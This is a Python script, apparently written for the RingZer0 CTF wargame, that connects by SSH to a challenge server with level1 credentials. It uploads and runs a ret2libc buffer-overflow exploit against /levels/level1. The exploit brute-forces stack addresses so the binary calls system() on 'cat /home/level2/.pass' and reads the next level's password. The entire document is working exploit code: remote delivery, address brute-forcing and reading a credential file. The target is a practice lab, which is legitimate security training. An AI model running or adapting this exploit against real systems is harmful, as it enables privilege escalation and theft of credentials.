#!/usr/bin/env python3
import paramiko, textwrap, time, shlex, sys
HOST='challenges.ringzer0ctf.com'; PORT=10080; USER='level1'; PASSWORD='level1'
remote = r'''#!/usr/bin/python2
import struct, subprocess, sys, os, signal
OFFSET=1036
SYSTEM=0xb7e24040
EXIT=0xb7e16990
CMD='cat /home/level2/.pass #'
def p32(x): return struct.pack('<I', x)
def make(arg): return CMD + 'A'*(OFFSET-len(CMD)) + p32(SYSTEM)+p32(EXIT)+p32(arg)
addrs=[]
for base in [0xbffff490,0xbffff890,0xbffff090,0xbfffec90,0xbfffe890,0xbfffe490,0xbfffe090,0xbfffd890,0xbfffd090,0xbfffc890,0xbfffc090]:
    for d in range(-0x1000,0x1001,0x10):
        a=(base+d)&0xffffffff
        s=p32(a)
        if '\x00' in s or '\x0a' in s: continue
        if a not in addrs: addrs.append(a)
for i,a in enumerate(addrs):
    p=subprocess.Popen(['/levels/level1', make(a)], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    waited=0
    while p.poll() is None and waited < 20:
        import time; time.sleep(0.05); waited += 1
    if p.poll() is None:
        try: p.kill()
        except: pass
    o,e=p.communicate()
    if o.strip() and 'not found' not in o:
        print('HIT %#x %r %r' % (a,o,e))
        sys.stdout.write(o)
        sys.exit(0)
    if e and i % 100 == 0:
        print('control/noarg %#x %r' % (a,e[:80])); sys.stdout.flush()
    if i % 200 == 0:
        print('tried %d %#x' % (i,a)); sys.stdout.flush()
print('NOHIT %d' % len(addrs))
sys.exit(1)
'''

def shq(s): return "'"+s.replace("'","'\\''")+"'"

c=paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect(HOST, port=PORT, username=USER, password=PASSWORD, timeout=12)
path='/tmp/codex_ret2_%d.py'%int(time.time())
cmd="cat > %s <<'PY'\n%s\nPY\nchmod 700 %s\n/usr/bin/python2 %s; rc=$?; rm -f %s; exit $rc"%(path,remote,path,path,path)
stdin, stdout, stderr=c.exec_command(cmd, timeout=120)
print(stdout.read().decode('latin-1','replace'))
print(stderr.read().decode('latin-1','replace'))
print('rc', stdout.channel.recv_exit_status())
c.close()
